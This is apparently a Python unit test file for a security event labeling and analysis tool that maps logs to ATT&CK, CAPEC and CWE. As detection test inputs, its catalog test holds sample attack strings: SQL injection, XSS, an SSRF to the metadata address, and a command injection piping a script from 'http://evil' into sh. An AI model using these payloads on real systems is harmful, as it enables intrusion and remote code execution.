"""수집/자산 설정, 라벨링, 분석, 파이프라인 통합 테스트 (표준 라이브러리만 사용)."""

from __future__ import annotations

from pathlib import Path
import contextlib
import io
import json
import tempfile
import unittest

from custom_security_kb import cli

from custom_security_kb.analysis import (
    analyze_events,
    attack_heatmap,
    build_attack_flows,
    kill_chains,
    port_distribution,
    render_markdown,
    threat_model_summary,
    time_series,
)
from custom_security_kb.catalog import catalog_stats, find_mapping, match_text, tactic_for
from custom_security_kb.config import (
    AssetConfig,
    AssetRegistry,
    ConfigError,
    LogSourceConfig,
    load_log_sources,
    validate_config,
)
from custom_security_kb.kb_engine import CustomSecurityKB
from custom_security_kb.labeling import (
    EventLabeler,
    LABEL_AI_PRELABELED,
    LABEL_BENIGN,
    LABEL_GOLD,
    LABEL_PENDING,
    parse_events_jsonl,
)
from custom_security_kb.pipeline import SecurityKnowledgePipeline

ROOT = Path(__file__).resolve().parents[1]
SAMPLE_EVENTS = ROOT / "sample_data" / "threatgraph_security_events.jsonl"


def _sample_records():
    return parse_events_jsonl(SAMPLE_EVENTS.read_text(encoding="utf-8"))


class TestConfig(unittest.TestCase):
    def test_default_configs_load_and_cross_validate(self) -> None:
        assets = AssetRegistry.load()
        sources = load_log_sources()
        self.assertEqual(len(assets), 6)
        self.assertEqual(len(sources), 6)
        self.assertEqual(validate_config(assets, sources), [])
        for asset in assets:
            self.assertGreaterEqual(asset.criticality_weight, 1.0)
            self.assertLessEqual(asset.criticality_weight, 2.0)

    def test_asset_weight_out_of_range_rejected(self) -> None:
        with self.assertRaises(ConfigError):
            AssetConfig(asset_id="a", name="A", criticality_weight=2.5)
        with self.assertRaises(ConfigError):
            AssetConfig(asset_id="a", name="A", criticality_weight=0.5)

    def test_unknown_target_asset_is_warning(self) -> None:
        assets = AssetRegistry.from_list(
            [{"asset_id": "a", "name": "A", "criticality_weight": 1.0}]
        )
        source = LogSourceConfig(
            source_id="s1", name="S1", source_type="WAF", target_asset_id="missing"
        )
        warnings = validate_config(assets, [source])
        self.assertTrue(any("missing" in warning for warning in warnings))

    def test_yaml_config_explicitly_rejected(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "assets.yaml"
            path.write_text("assets: []\n", encoding="utf-8")
            with self.assertRaises(ConfigError):
                AssetRegistry.load(path)

    def test_duplicate_asset_id_rejected(self) -> None:
        with self.assertRaises(ConfigError):
            AssetRegistry.from_list(
                [
                    {"asset_id": "a", "name": "A"},
                    {"asset_id": "a", "name": "B"},
                ]
            )


class TestCatalog(unittest.TestCase):
    def test_signature_matching(self) -> None:
        self.assertEqual(match_text("1 UNION SELECT password FROM users")[0].attack_id, "T1190")
        self.assertEqual(
            match_text("<svg onload=alert(1)>")[0].attack_type, "Cross-Site Scripting"
        )
        self.assertEqual(
            match_text("GET /fetch?url=http://169.254.169.254/")[0].attack_type, "SSRF"
        )
        self.assertEqual(
            match_text("; curl http://evil/a.sh | sh")[0].attack_type, "Command Injection"
        )

    def test_find_mapping_and_tactic(self) -> None:
        mapping = find_mapping(attack_id="T1190", capec_id="CAPEC-66", cwe_id="CWE-89")
        self.assertIsNotNone(mapping)
        assert mapping is not None
        self.assertEqual(mapping.attack_type, "SQL Injection")
        self.assertEqual(tactic_for(mapping.tactic_id).order, 2)

    def test_catalog_stats(self) -> None:
        stats = catalog_stats()
        self.assertGreaterEqual(stats["mappings"], 10)
        self.assertEqual(stats["tactics"], 13)


class TestLabeling(unittest.TestCase):
    def setUp(self) -> None:
        self.assets = AssetRegistry.load()
        self.labeler = EventLabeler(assets=self.assets)

    def test_asset_weight_changes_risk_score(self) -> None:
        base = {
            "timestamp": "2026-12-08T01:00:00Z",
            "src_ip": "203.0.113.9",
            "dst_port": 8080,
            "raw_log": "GET /x?id=1 UNION SELECT 1--",
        }
        api = self.labeler.label_event(dict(base, event_id="A", dst_asset_id="asset-api-prod"))
        staging = self.labeler.label_event(
            dict(base, event_id="B", dst_asset_id="asset-staging")
        )
        self.assertEqual(api.asset_weight, 2.0)
        self.assertEqual(staging.asset_weight, 1.0)
        self.assertEqual(api.risk_score, round(staging.risk_score * 2, 1))

    def test_pii_is_masked_before_storage(self) -> None:
        jwt = (
            "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0."
            "dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U"
        )
        event = self.labeler.label_event(
            {
                "event_id": "PII-1",
                "timestamp": "2026-12-08T01:00:00Z",
                "dst_asset_id": "asset-api-prod",
                "dst_port": 8080,
                "raw_log": f"contact=hong@example.com authorization=Bearer {jwt}",
            }
        )
        self.assertTrue(event.pii_masked)
        self.assertNotIn("hong@example.com", event.raw_log_masked)
        self.assertNotIn(jwt, event.raw_log_masked)
        self.assertIn("[EMAIL_MASKED]", event.raw_log_masked)
        self.assertIn("[JWT_MASKED]", event.raw_log_masked)

    def test_explicit_gold_label_preserved(self) -> None:
        event = self.labeler.label_event(
            {
                "event_id": "G-1",
                "timestamp": "2026-12-08T01:00:00Z",
                "dst_asset_id": "asset-web-prod",
                "dst_port": 443,
                "raw_log": "GET /orders?id=1 UNION SELECT 1--",
                "attack_id": "T1190",
                "capec_id": "CAPEC-66",
                "cwe_id": "CWE-89",
                "label_status": "GOLD",
            }
        )
        self.assertEqual(event.label_status, LABEL_GOLD)
        self.assertEqual(event.attack_id, "T1190")
        self.assertGreaterEqual(event.confidence, 90)

    def test_benign_health_check(self) -> None:
        event = self.labeler.label_event(
            {
                "event_id": "B-1",
                "timestamp": "2026-12-08T01:00:00Z",
                "dst_asset_id": "asset-web-prod",
                "dst_port": 443,
                "raw_log": "GET /healthz HTTP/1.1 200 OK",
            }
        )
        self.assertEqual(event.label_status, LABEL_BENIGN)
        self.assertEqual(event.attack_id, "")

    def test_unmapped_event_is_pending(self) -> None:
        event = self.labeler.label_event(
            {
                "event_id": "U-1",
                "timestamp": "2026-12-08T01:00:00Z",
                "raw_log": "kernel module loaded successfully",
            }
        )
        self.assertEqual(event.label_status, LABEL_PENDING)

    def test_asset_inferred_from_unique_port(self) -> None:
        event = self.labeler.label_event(
            {
                "event_id": "P-1",
                "timestamp": "2026-12-08T01:00:00Z",
                "dst_port": 5432,
                "raw_log": "SELECT 1",
            }
        )
        self.assertEqual(event.dst_asset_id, "asset-db-prod")
        self.assertEqual(event.asset_weight, 1.9)


class TestAnalysis(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.assets = AssetRegistry.load()
        cls.events = EventLabeler(assets=cls.assets).label_events(_sample_records())

    def test_time_series_totals_and_order(self) -> None:
        series = time_series(self.events)
        self.assertEqual(sum(item["total"] for item in series), len(self.events))
        buckets = [item["bucket"] for item in series]
        self.assertEqual(buckets, sorted(buckets))
        self.assertTrue(all("avg_risk" in item for item in series))

    def test_port_distribution_includes_expected_ports(self) -> None:
        ports = {item["port"] for item in port_distribution(self.events)}
        self.assertTrue({443, 5432, 8080, 22}.issubset(ports))

    def test_attack_flow_has_five_stages(self) -> None:
        flows = build_attack_flows(self.events)
        self.assertTrue(flows)
        for flow in flows:
            self.assertEqual(len(flow["steps"]), 5)
            self.assertEqual(
                [step["stage"] for step in flow["steps"]],
                ["출발지 IP", "목적지 자산:포트", "ATT&CK", "CAPEC", "CWE"],
            )

    def test_heatmap_and_kill_chains(self) -> None:
        heatmap = attack_heatmap(self.events)
        self.assertTrue(heatmap["rows"])
        self.assertTrue(heatmap["columns"])
        self.assertTrue(heatmap["cells"])
        chains = kill_chains(self.events)
        self.assertTrue(chains)
        for chain in chains:
            stages = [stage["tactic_id"] for stage in chain["stages"]]
            orders = [tactic_for(tactic).order for tactic in stages]
            self.assertEqual(orders, sorted(orders))
            self.assertGreaterEqual(len(stages), 2)
            self.assertLessEqual(chain["composite_score"], 100)

    def test_threat_model_and_markdown(self) -> None:
        threat = threat_model_summary(self.events)
        self.assertGreaterEqual(threat["overall_risk_score"], 0)
        self.assertLessEqual(threat["overall_risk_score"], 100)
        self.assertTrue(threat["recommendations"])
        report = analyze_events(self.events)
        markdown = render_markdown(report)
        self.assertIn("시간대별 추이", markdown)
        self.assertIn("킬체인 인시던트", markdown)
        self.assertIn("위협 모델링", markdown)


class TestPipeline(unittest.TestCase):
    def test_pipeline_processes_sample(self) -> None:
        pipeline = SecurityKnowledgePipeline.from_config()
        events = pipeline.process_file(SAMPLE_EVENTS)
        self.assertEqual(len(events), 25)
        statuses = {event.label_status for event in events}
        self.assertTrue({LABEL_GOLD, LABEL_AI_PRELABELED, LABEL_BENIGN, LABEL_PENDING}.issubset(statuses))
        report = pipeline.analyze(events)
        self.assertEqual(report["summary"]["total_events"], 25)

    def test_gold_promotion_is_idempotent(self) -> None:
        pipeline = SecurityKnowledgePipeline.from_config(kb_path=None)
        self.assertIsNotNone(pipeline.kb)
        events = pipeline.process_file(SAMPLE_EVENTS)
        gold = next(event for event in events if event.event_id == "EVT-1021")
        self.assertTrue(pipeline.promote_gold(gold))
        self.assertEqual(len(pipeline.kb), 1)
        self.assertFalse(pipeline.promote_gold(gold))
        self.assertEqual(len(pipeline.kb), 1)

    def test_run_with_promote_gold(self) -> None:
        pipeline = SecurityKnowledgePipeline.from_config(kb_path=None)
        result = pipeline.run(SAMPLE_EVENTS.read_text(encoding="utf-8"), promote_gold=True)
        self.assertEqual(result.ingest_added, 1)
        self.assertEqual(len(result.events), 25)
        self.assertIsNotNone(result.ingest_report)
        self.assertEqual(result.ingest_report["added"], 1)

    def test_run_without_kb_does_not_promote(self) -> None:
        pipeline = SecurityKnowledgePipeline.from_config(kb_path=None)
        result = pipeline.run(SAMPLE_EVENTS.read_text(encoding="utf-8"))
        self.assertEqual(result.ingest_added, 0)
        self.assertIsNone(result.ingest_report)


class TestCliPipeline(unittest.TestCase):
    def test_analyze_prelabel_and_pipeline_cli(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            report_path = root / "report.json"
            with contextlib.redirect_stdout(io.StringIO()):
                self.assertEqual(
                    cli.main(["analyze", "--events", str(SAMPLE_EVENTS), "--out", str(report_path)]),
                    0,
                )
            report = json.loads(report_path.read_text(encoding="utf-8"))
            self.assertEqual(report["summary"]["total_events"], 25)

            markdown_path = root / "report.md"
            with contextlib.redirect_stdout(io.StringIO()):
                self.assertEqual(
                    cli.main(
                        [
                            "analyze",
                            "--events",
                            str(SAMPLE_EVENTS),
                            "--format",
                            "markdown",
                            "--out",
                            str(markdown_path),
                        ]
                    ),
                    0,
                )
            self.assertIn("시간대별 추이", markdown_path.read_text(encoding="utf-8"))

            events_path = root / "events.jsonl"
            with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
                self.assertEqual(
                    cli.main(["prelabel", "--events", str(SAMPLE_EVENTS), "--out", str(events_path)]),
                    0,
                )
            self.assertEqual(len(events_path.read_text(encoding="utf-8").splitlines()), 25)

            db_path = root / "kb.jsonl"
            with contextlib.redirect_stdout(io.StringIO()):
                self.assertEqual(
                    cli.main(
                        [
                            "pipeline",
                            "--events",
                            str(SAMPLE_EVENTS),
                            "--db",
                            str(db_path),
                            "--promote-gold",
                        ]
                    ),
                    0,
                )
            self.assertTrue(db_path.exists())
            self.assertEqual(len(CustomSecurityKB.load(db_path)), 1)


if __name__ == "__main__":
    unittest.main()
